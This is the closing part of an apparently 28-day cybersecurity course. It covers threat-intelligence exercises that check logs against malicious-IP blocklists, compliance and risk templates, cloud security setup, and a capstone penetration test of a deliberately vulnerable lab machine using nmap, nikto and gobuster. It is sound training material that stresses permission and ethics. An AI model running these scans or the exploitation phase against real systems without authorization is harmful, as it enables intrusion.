```bash
# Download known malicious IPs
wget https://rules.emergingthreats.net/blockrules/emerging-botcc.rules
wget https://feeds.dshield.org/block.txt

# Parse and check against your logs
cat block.txt | grep -v "^#" | awk '{print $1}' | while read ip; do
  if grep -q "$ip" /var/log/auth.log; then
    echo "ALERT: Connection from known malicious IP: $ip"
  fi
done
```

**Exercise 5:** Create a threat intelligence report:

```
# Threat Intelligence Briefing
Date: ___
TLP: AMBER

## Summary
[Brief on current threat landscape]

## Active Threats
1. [Threat name] - [Brief description]
2. [Threat name] - [Brief description]

## Recommended Actions
1. [Action]
2. [Action]

## IOCs
- IPs: [list]
- Domains: [list]
- Hashes: [list]
```

---

## Day 25: Compliance & Risk Management

### Exercises

**Exercise 1:** Map security controls to frameworks:

```
For each control, identify which framework(s) require it:

Control: Firewall between networks
- PCI DSS: Requirement 1
- NIST CSF: PR.AC-5
- ISO 27001: A.13.1.1
- [Continue]

Control: Annual security awareness training
Control: Data encryption at rest
Control: Access reviews every 90 days
Control: Incident response plan
```

**Exercise 2:** Perform a simple risk assessment:

```
Asset: Customer database containing PII
Value: High
Threats: Data breach, insider threat, ransomware

Scenario:
- Vulnerability: Database accessible from internet
- Threat: Attacker exploits weak password
- Likelihood: High
- Impact: Critical (GDPR fines up to 4% revenue)
- Risk: CRITICAL

Mitigation:
1. Remove internet access
2. Implement MFA
3. Encrypt data
4. [Continue]
```

**Exercise 3:** Create a security policy document (one page):

```
Policy: Acceptable Use Policy
Owner: IT Security
Version: 1.0

1. Purpose
2. Scope
3. Policy
   a. Company resources are for business use
   b. No illegal activities
   c. No unauthorized software
   d. Passwords must meet complexity requirements
   e. Report security incidents immediately
4. Enforcement
5. Exceptions
6. Review cycle
```

**Exercise 4:** Understand key compliance requirements:

```
PCI DSS (4 levels of requirements):
1. Build and maintain secure network
2. Protect cardholder data
3. Maintain vulnerability program
4. Implement access control
5. Monitor and test networks
6. Maintain security policy

Pick one requirement from each and explain how to implement it.
```

**Exercise 5:** Research a recent data breach and identify what failed:

```
Breach: [Choose one]
- What compliance requirement was violated?
- What security control failed?
- What was the impact?
- What should have been done differently?
```

---

## Day 26: Cloud Security

### Exercises

**Exercise 1:** Set up a cloud security lab (free tier):

```bash
# AWS Free Tier or GCP Free Tier

# Example: AWS Setup
# 1. Create AWS account
# 2. Enable MFA on root account
# 3. Create IAM user with admin permissions
# 4. Create an S3 bucket and test its security

# Check bucket security
aws s3api get-public-access-block --bucket your-bucket
```

**Exercise 2:** Evaluate cloud security posture:

```bash
# Using CloudSploit (open source)
git clone https://github.com/aquasecurity/cloudsploit
cd cloudsploit
npm install

# Run security scan
./index.js --cloud aws
```

**Exercise 3:** Configure IAM with least privilege:

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": [
        "s3:ListBucket",
        "s3:GetObject"
      ],
      "Resource": [
        "arn:aws:s3:::company-data",
        "arn:aws:s3:::company-data/*"
      ]
    }
  ]
}
```

**Exercise 4:** Set up CloudTrail (AWS) or equivalent:

```bash
# Enable CloudTrail
aws cloudtrail create-trail --name my-trail --s3-bucket-name my-cloudtrail-bucket
aws cloudtrail start-logging --name my-trail

# Check for suspicious activity
# Go to CloudTrail in AWS console
# Filter by: eventName=ConsoleLogin, errorMessage contains "Failed"
```

**Exercise 5:** Create a cloud security checklist:

```
[ ] MFA enabled on root account
[ ] IAM users have least privilege
[ ] S3 buckets not publicly accessible
[ ] Security groups are restrictive
[ ] Encryption enabled on all data
[ ] CloudTrail enabled
[ ] GuardDuty enabled
[ ] Regular security assessments scheduled
[ ] Incident response plan for cloud
```

---

## Day 27: Capstone Project Planning

### Project: Full Security Assessment of a Test Environment

**Objective:** Conduct a complete security assessment of a deliberately vulnerable target (Metasploitable 2 or similar).

**Deliverables:**
1. Full penetration test report
2. Risk assessment
3. Remediation recommendations
4. Executive summary

**Project Plan:**

```bash
# Phase 1: Planning (30 min)
# Define scope, rules of engagement

# Phase 2: Reconnaissance (30 min)
whois, DNS enumeration, Google dorking

# Phase 3: Scanning (45 min)
nmap -sV -sC -p- TARGET
nikto -h TARGET
gobuster dir -u TARGET

# Phase 4: Enumeration (45 min)
# Deep dive on each service found

# Phase 5: Vulnerability Analysis (30 min)
# Map findings to CVEs

# Phase 6: Exploitation (60 min)
# Controlled exploitation
# Document proof of concept

# Phase 7: Post-Exploitation (30 min)
# Document access level
# Find sensitive data

# Phase 8: Reporting (60 min)
# Write comprehensive report
```

---

## Day 28: Capstone Project - Final Delivery

### Complete and Submit Your Security Assessment

**Report Structure:**

```markdown
# Security Assessment Report

## 1. Executive Summary
- Brief overview (1 paragraph)
- Key findings count
- Overall risk rating

## 2. Scope
- Target IPs/domains
- Testing dates
- Rules of engagement

## 3. Methodology
- Approach used
- Tools used
- Phases followed

## 4. Findings (by severity)

### Critical (CVSS 9.0-10.0)
**Finding 1:** [Title]
- Description:
- Impact:
- CVSS Score:
- Proof of Concept:
- Remediation:

### High (CVSS 7.0-8.9)
**Finding 2:** [Title]
...

### Medium (CVSS 4.0-6.9)
...

### Low (CVSS 0.1-3.9)
...

## 5. Risk Assessment
- Asset criticality
- Threat likelihood
- Overall risk score

## 6. Recommendations
- Immediate actions
- Short-term improvements
- Long-term strategy

## 7. Appendix
- Command outputs
- Screenshots
- References
```

**Presentation (5 minutes):**
```
1. What did you test? (30 sec)
2. What did you find? (90 sec)
3. What is the risk? (60 sec)
4. How to fix it? (60 sec)
5. Key takeaway (30 sec)
```

---

## Congratulations! You've Completed All 28 Days!

### What You've Achieved

| Week | Focus | Skills |
|------|-------|--------|
| Week 1 | Foundations | Networking, OS, security principles, basic tools |
| Week 2 | Core Concepts | Cryptography, web security, malware, access control |
| Week 3 | Advanced | Pentesting, exploitation, forensics, log analysis |
| Week 4 | Professional | Incident response, SOC, compliance, cloud security |

### Next Steps
1. **Get certified** - Security+, CEH, OSCP
2. **Practice daily** - TryHackMe, HackTheBox, PicoCTF
3. **Build a home lab** - Practice safely at home
4. **Specialize** - Choose: Pentesting, SOC, Forensics, GRC, Cloud
5. **Join the community** - Conferences, meetups, Discord
6. **Stay ethical** - Always have permission

### Keep Learning!
- Read security news daily (The Hacker News, BleepingComputer)
- Follow security researchers on Twitter/X
- Practice on CTF platforms
- Contribute to open source security tools
- Never stop learning - the field evolves constantly

---

*Stay curious. Stay ethical. Keep learning. Protect the digital world.*
